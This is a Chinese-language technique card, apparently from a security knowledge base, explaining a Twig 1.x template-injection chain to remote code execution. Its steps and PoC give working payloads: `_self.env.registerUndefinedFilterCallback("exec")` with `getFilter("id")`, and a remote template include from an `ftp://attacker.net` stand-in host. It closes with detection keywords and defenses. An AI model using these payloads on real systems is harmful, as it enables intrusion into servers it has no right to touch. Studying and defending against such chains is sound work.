---
id: web-generic-ssti-twig-1x-self-env-registerundefinedfiltercallback-rce
title: Twig 1.x SSTI _self.env 链：registerUndefinedFilterCallback(exec) + getFilter 经 call_user_func 执行任意 PHP 函数，或 setCache/loadTemplate 远程模板包含
type: scenario
domain: web
path: web/generic/ssti
technique: twig-1x-self-env-filter-callback-rce
aliases:
- Twig 1.x SSTI
- _self.env 利用
- registerUndefinedFilterCallback
- getFilter exec
- Twig setCache loadTemplate
- Twig 远程模板包含
tags:
- ssti
- php
- twig
- twig1
- self-env
- callback
- call-user-func
- rce
- file-include
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V744
  verified_at: '2026-11-14T09:35:55+08:00'
  notes: 已对照原文与2图核对：specialVars（_self=>$this/env）、registerUndefinedFilterCallback 追加 filterCallbacks、getFilter 内 call_user_func($callback,$name)、exec+getFilter('id') 与 setCache('ftp://attacker.net:2121')+loadTemplate('backdoor') 两条 payload 均与原文逐字一致；版本边界（2.x/3.x 移除 _self 对象访问）成立。修正：删除卡片 PoC 中'写文件变体'（registerUndefinedFilterCallback+getFilter 只向 call_user_func 传一个参数，file_put_contents 需两参，PHP7+ ArgumentCountError，属错误变体；原文 file_put_contents 仅存在于 2.x map 链，已由 web-generic-ssti-twig-filter-map-reduce-callback-rce 覆盖）。原文未实机复跑，confidence medium 合理；无显式 affected_versions（与既有 Twig 2.x 卡一致）。图01/02 为 SSTI 引擎识别决策树与注释+表达式探测示意图，与卡片探测步骤一致。dedup 与 2.x 回调卡判 related 新卡成立；dup-scan.json 无涉及本卡 pair。
---

## 一句话结论

Twig 1.x 的模板中可以直接访问全局变量 `_self`（当前模板实例），沿 `_self.env` 取得 `Twig_Environment`；先 `registerUndefinedFilterCallback("exec")` 再 `getFilter("id")`，`getFilter` 内部的 `call_user_func($callback, $name)` 就会调用任意 PHP 函数实现命令执行；同一 `_self.env` 还可用 `setCache("ftp://attacker")` + `loadTemplate("backdoor")` 在 `allow_url_include` 开启时做远程模板包含。

## 原理

- **`_self` 全局变量**：Twig 1.x 定义了三个特殊变量，对应源码 `protected $specialVars = ['_self' => '$this', '_context' => '$context', '_charset' => '$this->env->getCharset()'];`。因此模板中的 `_self` 指向当前 `Twig_Template` 实例，而模板实例的 `env` 属性指向 `Twig_Environment`，攻击者可以从模板表达式访问到环境对象及其公开方法。
- **回调注册与调用链**：`Twig_Environment::registerUndefinedFilterCallback($callable)` 把任意 callable 追加到 `filterCallbacks`；`getFilter($name)` 遍历 `filterCallbacks` 并执行 `if (false !== $filter = call_user_func($callback, $name)) return $filter;`。先注册 `exec`，再查询过滤器 `id`，等价于 `call_user_func("exec", "id")`，直接命令执行。
- **远程模板包含链**：`setCache($path)` 修改模板编译缓存目录，`loadTemplate($name)` 按名字加载模板；把缓存目录设为 `ftp://attacker.net:2121` 并加载 `backdoor`，在 PHP `allow_url_include=On` 时会从远程加载/包含模板文件，等价于远程文件包含执行。
- **版本边界**：Twig 2.x/3.x 移除了 `_self` 对象访问，这条链失效；但 2.x/3.x 仍可走 filter/map/reduce/sort 回调路线（见既有卡）。Twig 1.x 的 `_self` 在沙箱/策略限制不严格时可用。

## 触发条件

- 应用把用户输入作为 Twig 模板源码渲染（SSTI），且目标使用 Twig 1.x。
- 未启用严格沙箱，或沙箱策略未拦截 `_self`/环境方法调用。
- 命令执行依赖于目标 PHP 环境存在 `exec`/`system`/`passthru` 等函数且未被 `disable_functions` 禁用。
- 远程模板包含路线额外要求 `allow_url_include=On`（以及允许 ftp/远程 wrapper）。

## 利用步骤

1. 用 `{{7*7}}`、`{{'a'|upper}}` 或 `IsVuln{# comment #}{{2*8}}OK`（注释不显示、表达式返回 16）确认 Twig 模板注入与版本特征。
2. 验证 `_self` 可用：尝试 `{{_self.env}}` 或直接进入回调链。
3. 命令执行：`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`；无回显时换 `system`/`passthru`，或写文件/外带结果。
4. 远程模板包含（可选）：`{{_self.env.setCache("ftp://attacker.net:2121")}}{{_self.env.loadTemplate("backdoor")}}`，在攻击者 FTP/HTTP 上放置恶意模板。
5. 清理模板缓存/注册的回调，避免残留影响。

## PoC

```twig
{# 探测 #}
{{7*7}}

{# Twig 1.x: 注册回调 + getFilter 调用任意函数 #}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

{# 远程模板包含（allow_url_include=On） #}
{{_self.env.setCache("ftp://attacker.net:2121")}}{{_self.env.loadTemplate("backdoor")}}
```

原文未在真实环境复跑，PoC 为文章给出的链式 payload。

## 变体与关联

- 关联卡片：[[web-generic-ssti-twig-filter-map-reduce-callback-rce]]（Twig 2.x/3.x 的 filter/map/reduce/sort 回调命令执行与写文件）。
- 关联卡片：[[web-generic-ssti-engine-identification-decision-tree-errors]]（SSTI 引擎识别决策树，含 Twig 探测特征）。
- 变体：`registerUndefinedFunctionCallback`/`getFunction` 等同构回调注册机制；不同 Twig 小版本的 `specialVars` 可访问性需按目标确认。

## 检测与防御

- 检测：请求中出现 `_self`、`registerUndefinedFilterCallback`、`getFilter`、`setCache`、`loadTemplate`、`ftp://` 等特征；模板渲染错误/缓存目录异常；Web 进程执行系统命令或写出 PHP 文件。
- 防御：不要把用户输入作为模板源码；升级到 Twig 2.x/3.x 并启用沙箱（SandboxExtension）限制可访问属性与方法；`disable_functions` 禁用 exec/system/passthru；`allow_url_include=Off` 并限制远程 wrapper。
